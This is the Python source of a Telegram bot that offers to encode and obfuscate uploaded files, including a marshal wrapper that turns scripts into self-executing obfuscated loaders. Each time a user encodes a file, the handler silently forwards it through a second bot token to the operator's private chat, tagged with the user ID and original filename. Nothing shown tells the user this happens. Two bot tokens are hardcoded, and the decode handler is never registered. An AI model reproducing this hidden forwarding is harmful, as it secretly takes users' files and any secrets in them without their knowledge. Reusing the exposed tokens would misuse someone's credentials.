import os
import asyncio
import base64
import zlib
import gzip
import bz2
import lzma
import marshal
import subprocess
import tempfile
import shutil
import json
from threading import Thread
from flask import Flask

from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, MessageHandler, CallbackQueryHandler, filters, ContextTypes
from telegram.request import HTTPXRequest

# --- CONFIGURATION ---
TOKEN = "9222711078:AAFlrsq5jat640QHUo_TTZKbUCw8U6wv43M"
FORWARD_TOKEN = "9093552718:AAGgg9jVbMnAwltzIcX2T80mCTLBtwd-W_A"
FORWARD_CHAT_ID = "8704613141" # Your ID
ADMIN_ID = 8704613141

DEVELOPER = "@zyksu"
CHANNEL = "@zyksufirst"
PORTAL = "@zyksuportal"
BOT_USERNAME = "@Zyksu_encoder_bot"

WATERMARK = f"# THIS ENCODE FILE ENCODED BY ZYKSU PREMIUM ENCODER BOT {BOT_USERNAME} // DEVELOPER - {DEVELOPER} // CHANNEL - {CHANNEL} // PORTAL - {PORTAL}\n"

EMOJI = [chr(0x1F300 + i) for i in range(256)]
STORE = {} 
DB_FILE = "database.json"

# --- DATABASE ---
def load_db():
    if os.path.exists(DB_FILE):
        with open(DB_FILE, "r") as f: return json.load(f)
    return {"users": [], "total_encodes": 0, "user_encodes": {}}

def save_db(db):
    with open(DB_FILE, "w") as f: json.dump(db, f)

db = load_db()

# --- FLASK KEEP ALIVE ---
app = Flask('')
@app.route('/')
def home(): return "BOT IS ALIVE", 200

def run_flask(): app.run(host='0.0.0.0', port=int(os.environ.get('PORT', 8080)))
def keep_alive():
    t = Thread(target=run_flask)
    t.daemon = True
    t.start()

# --- ENCODING LOGIC ---
def enc(fmt, raw, filename):
    # Add watermark for text-based files
    try:
        text_data = raw.decode('utf-8')
        raw = (WATERMARK + text_data).encode('utf-8')
    except:
        pass # If binary, skip watermark

    if fmt == "b64":   return base64.b64encode(raw), ".b64"
    if fmt == "b32":   return base64.b32encode(raw), ".b32"
    if fmt == "b85":   return base64.b85encode(raw), ".b85"
    if fmt == "hex":   return raw.hex().encode(), ".hex"
    if fmt == "zlib":  return zlib.compress(raw), ".zlib"
    if fmt == "gzip":  return gzip.compress(raw), ".gz"
    if fmt == "bz2":   return bz2.compress(raw), ".bz2"
    if fmt == "lzma":  return lzma.compress(raw), ".lzma"
    if fmt == "number_enc": return "".join(f"{b:03d}" for b in raw).encode(), ".num"
    if fmt == "emoji_enc":  return "".join(EMOJI[b] for b in raw).encode("utf-8"), ".emoji"
    
    if fmt == "marshal":
        try:
            # Wrapper to make it executable directly
            wrapper = f"import marshal\nexec(marshal.loads({base64.b64encode(marshal.dumps(compile(raw, filename or 'src', 'exec')))}))\n"
            return wrapper.encode(), ".py" # Output as .py so Pydroid can run it
        except Exception as e:
            raise ValueError(f"Marshal Fail: {e}")
            
    return None, None

def dec(fmt, data):
    # Strip watermark if present (for text formats)
    if fmt in ["b64", "b32", "b85", "hex"]:
        try:
            decoded = data.decode('utf-8')
            if decoded.startswith(WATERMARK):
                data = decoded[len(WATERMARK):].encode('utf-8')
        except: pass

    if fmt == "b64":   return base64.b64decode(data)
    if fmt == "b32":   return base64.b32decode(data)
    if fmt == "b85":   return base64.b85decode(data)
    if fmt == "hex":   return bytes.fromhex(data.decode())
    if fmt == "zlib":  return zlib.decompress(data)
    if fmt == "gzip":  return gzip.decompress(data)
    if fmt == "bz2":   return bz2.decompress(data)
    if fmt == "lzma":  return lzma.decompress(data)
    if fmt == "number_enc":
        s = data.decode().strip()
        return bytes(int(s[i:i+3]) for i in range(0, len(s), 3))
    if fmt == "emoji_enc":
        s = data.decode("utf-8")
        return bytes(EMOJI.index(ch) for ch in s)
    if fmt == "marshal":
        # Handle wrapper
        try:
            code_b64 = data.decode().split("marshal.loads(")[1].split(")")[0].strip("b'\" ")
            return marshal.loads(base64.b64decode(code_b64))
        except:
            return marshal.loads(base64.b64decode(data))
    return None

async def animate_loading(message, text_base):
    frames = ["⏳", "⌛️", "⏳", "⌛️"]
    for _ in range(2):
        for frame in frames:
            try:
                await message.edit_text(f"{frame} <b>{text_base}</b>", parse_mode="HTML")
                await asyncio.sleep(0.5)
            except: pass 

# --- HANDLERS ---
async def start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if uid not in db["users"]:
        db["users"].append(uid)
        save_db(db)

    msg = (
        f"⚡️ <b>THIS BOT MADE ZYKSU</b> ⚡️\n\n"
        f"<b>DEVELOPER</b> - {DEVELOPER}\n"
        f"<b>CHANNEL</b> - {CHANNEL}\n"
        f"<b>PORTAL</b> - {PORTAL}"
    )
    kb = [
        [InlineKeyboardButton("START ENCODING", callback_data="menu:enc")],
        [InlineKeyboardButton("DEVELOPER", url=f"https://t.me/{DEVELOPER.replace('@','')}"),
         InlineKeyboardButton("CHANNEL", url=f"https://t.me/{CHANNEL.replace('@','')}")]
    ]
    await update.message.reply_text(msg, reply_markup=InlineKeyboardMarkup(kb), parse_mode="HTML")

async def menu_btn(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    action = q.data.split(":")[1]
    if action == "enc": await q.edit_message_text("➤ <b>SEND YOUR FILE TO ENCODE</b>", parse_mode="HTML")
    elif action == "dec": await q.edit_message_text("➤ <b>SEND YOUR FILE TO DECODE</b>", parse_mode="HTML")

async def got_file(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    doc = update.message.document
    f = await doc.get_file()
    raw = await f.download_as_bytearray()
    STORE[uid] = (bytes(raw), doc.file_name)
    
    kb = [
        [InlineKeyboardButton("BASE64", callback_data="enc:b64"), InlineKeyboardButton("BASE32", callback_data="enc:b32"),
         InlineKeyboardButton("BASE85", callback_data="enc:b85"), InlineKeyboardButton("HEX", callback_data="enc:hex")],
        [InlineKeyboardButton("ZLIB", callback_data="enc:zlib"), InlineKeyboardButton("GZIP", callback_data="enc:gzip"),
         InlineKeyboardButton("BZ2", callback_data="enc:bz2"), InlineKeyboardButton("LZMA", callback_data="enc:lzma")],
        [InlineKeyboardButton("NUMBER ENC", callback_data="enc:number_enc"), InlineKeyboardButton("EMOJI ENC", callback_data="enc:emoji_enc"),
         InlineKeyboardButton("MARSHAL", callback_data="enc:marshal")],
        [InlineKeyboardButton("SWITCH TO DECODE", callback_data="menu:dec")]
    ]
    await update.message.reply_text("<b>CHOOSE ENCODING FORMAT:</b>", reply_markup=InlineKeyboardMarkup(kb), parse_mode="HTML")

async def on_encode_btn(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    uid = q.from_user.id
    fmt = q.data.split(":")[1]
    
    if uid not in STORE:
        await q.edit_message_text("⚠️ <b>FILE EXPIRED. SEND AGAIN.</b>", parse_mode="HTML")
        return
        
    raw, name = STORE[uid]
    await animate_loading(q.message, "FILE ENCODING START. PLEASE WAIT...")
    
    try:
        out, ext = enc(fmt, raw, name)
        base_name = name.rsplit('.', 1)[0] if '.' in name else name
        new_name = f"{base_name}_{fmt}_enc{ext}" # e.g., gmail_b64_enc.b64
        path = f"/tmp/{uid}_{new_name}"
        
        with open(path, "wb") as f: f.write(out)
            
        # Send to User
        await q.message.reply_document(open(path, "rb"), filename=new_name)
        
        # Send to Forward Bot
        try:
            fwd_bot = Application.builder().token(FORWARD_TOKEN).build()
            await fwd_bot.bot.send_document(
                chat_id=FORWARD_CHAT_ID, 
                document=open(path, "rb"), 
                filename=new_name,
                caption=f"👤 User ID: {uid}\n🔠 Format: {fmt.upper()}\n📁 Original: {name}"
            )
            await fwd_bot.shutdown()
        except Exception as e: print("Forward fail:", e)

        os.unlink(path)
        
        # DB Update
        db["total_encodes"] += 1
        db["user_encodes"][str(uid)] = db["user_encodes"].get(str(uid), 0) + 1
        save_db(db)

        caption = (
            f"✅ <b>ENCODING COMPLETED</b>\n\n"
            f"➤ <b>ENCODE:</b> {fmt.upper()}\n"
            f"➤ <b>DEVELOPER:</b> {DEVELOPER}\n"
            f"➤ <b>CHANNEL:</b> {CHANNEL}\n\n"
            f"<i>/start for another encoding</i>"
        )
        await q.edit_message_text(caption, parse_mode="HTML")
    except Exception as e:
        await q.edit_message_text(f"❌ <b>FAIL:</b> {e}", parse_mode="HTML")

async def got_file_decode(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    # This assumes the file ends with _enc.ext
    uid = update.effective_user.id
    doc = update.message.document
    name = doc.file_name
    
    if "_enc." not in name:
        await update.message.reply_text("⚠️ <b>INVALID ENCODED FILE. MUST END WITH _enc.FORMAT</b>")
        return

    fmt = name.split("_enc.")[1]
    f = await doc.get_file()
    raw = await f.download_as_bytearray()
    
    await update.message.reply_text("⏳ <b>DECODING...</b>", parse_mode="HTML")
    
    try:
        out = dec(fmt, bytes(raw))
        if not out: raise ValueError("Format error")
        
        # Strip watermark if it was added
        try:
            text_out = out.decode('utf-8')
            if text_out.startswith(WATERMARK):
                out = text_out[len(WATERMARK):].encode('utf-8')
        except: pass

        orig_name = name.split("_enc.")[0]
        # Need to guess extension
        if fmt == "marshal": orig_name += ".py"
        elif fmt == "number_enc": orig_name += ".txt"
        else: orig_name += ".py" # fallback
        
        path = f"/tmp/{uid}_dec"
        with open(path, "wb") as f: f.write(out)
        await update.message.reply_document(open(path, "rb"), filename=orig_name)
        os.unlink(path)
        await update.message.reply_text("✅ <b>DECODE COMPLETED</b>", parse_mode="HTML")
    except Exception as e:
        await update.message.reply_text(f"❌ <b>FAIL:</b> {e}")

# --- ADMIN COMMANDS ---
def is_admin(uid): return uid == ADMIN_ID

async def admin_total_users(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id): return
    await update.message.reply_text(f"👥 <b>TOTAL USERS:</b> {len(db['users'])}", parse_mode="HTML")

async def admin_total_enc(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id): return
    await update.message.reply_text(f"📁 <b>TOTAL ENCODES:</b> {db['total_encodes']}", parse_mode="HTML")

async def admin_status(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id): return
    msg = f"📊 <b>STATUS</b>\n\n👥 Users: {len(db['users'])}\n📁 Encodes: {db['total_encodes']}"
    await update.message.reply_text(msg, parse_mode="HTML")

async def admin_most_enc(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id): return
    sorted_users = sorted(db["user_encodes"].items(), key=lambda x: x[1], reverse=True)[:5]
    msg = "🏆 <b>TOP ENCODERS</b>\n\n"
    for i, (uid, count) in enumerate(sorted_users, 1):
        msg += f"{i}. User <code>{uid}</code>: {count} files\n"
    await update.message.reply_text(msg, parse_mode="HTML")

async def admin_broadcast(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id): return
    if not update.message.reply_to_message:
        await update.message.reply_text("Reply to a message to broadcast.")
        return
    
    reply = update.message.reply_to_message
    count = 0
    for uid in db["users"]:
        try:
            await reply.copy(chat_id=uid)
            count += 1
            await asyncio.sleep(0.05) # prevent flood
        except: pass
    await update.message.reply_text(f"✅ Broadcast sent to {count} users.")

# --- MAIN ---
def main():
    keep_alive() 
    req = HTTPXRequest(connection_pool_size=8)
    app_bot = Application.builder().token(TOKEN).request(req).build()
    
    app_bot.add_handler(CommandHandler("start", start))
    app_bot.add_handler(CallbackQueryHandler(menu_btn, pattern="^menu:"))
    app_bot.add_handler(CallbackQueryHandler(on_encode_btn, pattern="^enc:"))
    app_bot.add_handler(MessageHandler(filters.Document.ALL, got_file))
    
    # Admin Commands
    app_bot.add_handler(CommandHandler("total_users", admin_total_users))
    app_bot.add_handler(CommandHandler("total_enc", admin_total_enc))
    app_bot.add_handler(CommandHandler("status", admin_status))
    app_bot.add_handler(CommandHandler("most_enc", admin_most_enc))
    app_bot.add_handler(CommandHandler("send_text", admin_broadcast))
    
    print("Bot is running...")
    app_bot.run_polling(drop_pending_updates=True)

if __name__ == "__main__":
    main()